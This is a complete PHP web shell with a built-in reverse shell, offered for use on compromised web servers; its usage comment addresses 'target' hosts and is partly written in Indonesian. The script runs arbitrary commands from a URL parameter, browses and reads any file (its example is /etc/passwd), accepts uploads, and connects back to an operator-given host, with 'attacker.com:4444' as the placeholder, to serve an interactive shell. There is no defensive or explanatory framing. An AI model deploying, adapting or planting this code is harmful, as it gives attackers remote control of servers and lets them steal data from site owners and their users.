<?php
/**
 * Simple Webshell + GSocket
 * Usage:
 *   http://target/shell.php                    -> panel default
 *   http://target/shell.php?cmd=id             -> command exec
 *   http://target/shell.php?dir=/var/www       -> file manager
 *   http://target/shell.php?read=/etc/passwd   -> baca file
 *   http://target/shell.php?gsocket=IP:PORT    -> reverse shell (gsocket)
 */

error_reporting(0);
@set_time_limit(0);
@ini_set('display_errors', 0);

$cwd = getcwd();

/* ===================== GSOCKET ===================== */
if (isset($_GET['gsocket']) && $_GET['gsocket'] !== '') {

    $parts = explode(':', $_GET['gsocket']);
    $host  = $parts[0];
    $port  = (int)($parts[1] ?? 0);

    $sock = @fsockopen($host, $port, $errno, $errstr, 10);
    if (!$sock) {
        die("GSocket failed: $errstr ($errno)");
    }

    fwrite($sock, "=== Connected! ===\n");
    fwrite($sock, "Server : " . php_uname() . "\n");
    fwrite($sock, "User   : " . get_current_user() . "\n");
    fwrite($sock, "CWD    : $cwd\n\n");

    while (!feof($sock)) {
        fwrite($sock, "shell> ");
        $line = fgets($sock, 2048);
        if ($line === false) break;
        $cmd = trim($line);
        if ($cmd === '')      continue;
        if ($cmd === 'exit')  break;

        // cd built-in
        if (preg_match('/^cd\s+(.*)$/', $cmd, $m)) {
            $dir = trim($m[1]);
            if (is_dir($dir)) $cwd = realpath($dir);
            fwrite($sock, "CWD: $cwd\n");
            continue;
        }

        $out = shell_exec("cd " . escapeshellarg($cwd) . " && $cmd 2>&1");
        fwrite($sock, ($out !== null ? $out : "(no output)") . "\n");
    }

    fclose($sock);
    exit;
}

/* ===================== COMMAND EXEC ===================== */
if (isset($_GET['cmd'])) {
    header('Content-Type: text/plain; charset=utf-8');
    echo shell_exec($_GET['cmd']);
    exit;
}

/* ===================== FILE MANAGER ===================== */
if (isset($_GET['dir'])) {
    $cwd = realpath($_GET['dir']) ?: $cwd;
    echo "<h3>Dir: " . htmlspecialchars($cwd) . "</h3>";
    echo "<a href='?dir=" . urlencode(dirname($cwd)) . "'>..</a><hr>";
    foreach (scandir($cwd) as $f) {
        if ($f === '.') continue;
        $p    = $cwd . '/' . $f;
        $type = is_dir($p) ? '[DIR]' : '[' . filesize($p) . ' B]';
        echo "<a href='?dir=" . urlencode($p) . "'>$type " . htmlspecialchars($f) . "</a> ";
        echo "<a href='?read=" . urlencode($p) . "'>[read]</a><br>";
    }
    exit;
}

if (isset($_GET['read'])) {
    echo "<pre>" . htmlspecialchars(file_get_contents($_GET['read'])) . "</pre>";
    exit;
}

/* ===================== UPLOAD ===================== */
if (!empty($_FILES['file']['name'])) {
    $dest = $cwd . '/' . basename($_FILES['file']['name']);
    echo move_uploaded_file($_FILES['file']['tmp_name'], $dest)
        ? "Uploaded: " . htmlspecialchars($dest) . "<br>"
        : "Upload failed<br>";
}

/* ===================== DEFAULT PANEL ===================== */
echo "<h2>Webshell + GSocket</h2>";
echo "<b>Server :</b> " . php_uname() . "<br>";
echo "<b>User   :</b> " . get_current_user() . "<br>";
echo "<b>CWD    :</b> $cwd<br><br>";

echo "<h3>Command</h3>
<form method='get'>
  <input name='cmd' placeholder='id' style='width:300px'>
  <input type='submit' value='Run'>
</form>";

echo "<h3>GSocket (reverse shell)</h3>
<form method='get'>
  <input name='gsocket' placeholder='attacker.com:4444' style='width:300px'>
  <input type='submit' value='Connect'>
</form>";

echo "<h3>File Manager</h3><a href='?dir=.'>Browse Files</a>";

echo "<h3>Upload</h3>
<form method='post' enctype='multipart/form-data'>
  <input type='file' name='file'>
  <input type='submit' value='Upload'>
</form>";
?>
